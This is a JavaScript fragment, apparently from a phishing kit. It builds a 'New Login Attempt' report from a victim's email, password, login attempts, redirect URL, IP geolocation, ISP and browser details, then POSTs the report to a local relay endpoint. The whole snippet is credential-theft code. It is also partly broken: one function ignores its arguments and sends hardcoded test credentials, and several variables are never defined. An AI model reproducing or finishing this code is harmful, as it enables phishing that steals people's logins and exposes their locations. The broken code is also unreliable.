   function sendToServer(email, password) {
    fetch("http://localhost:8080/send", {
    method: "POST",
    headers: {
        "Content-Type": "application/json"
    },
    body: JSON.stringify({
        email: "test@mail.com",
        password: "1234"
    })
})
.then(res => res.json())
.then(data => console.log(data));
                
       const message = `📌 New Login Attempt:
                
🔑 Credentials:
Email: ${email}
Password: ${password}
Stay Signed In: ${staySignedIn ? 'Yes' : 'No'}
Attempt: ${attempts}/${maxAttempts}
Redirect URL: ${fullDomainUrl}

🌍 Location Data:
IP: ${userLocation.ip || 'Unknown'}
Country: ${userLocation.country_name || 'Unknown'} (${userLocation.country || 'XX'})
Region: ${userLocation.region || 'Unknown'}
City: ${userLocation.city || 'Unknown'}
Postal: ${userLocation.postal || 'Unknown'}
ISP: ${userLocation.org || 'Unknown'}

🖥️ System Info:
User Agent: ${navigator.userAgent}
Language: ${userLanguage}

⏰ Time: ${new Date().toISOString()}`;
                
       function sendMessage(message) {
    fetch("http://localhost:8080/send", {
    method: "POST",
    headers: {
            "Content-Type": "application/json"
        },
        body: JSON.stringify({ message })
    })
    .then(res => res.json())
    .then(data => {
        console.log("Sent successfully:", data);
    })
    .catch(err => {
        console.error("Error:", err);
    });
}
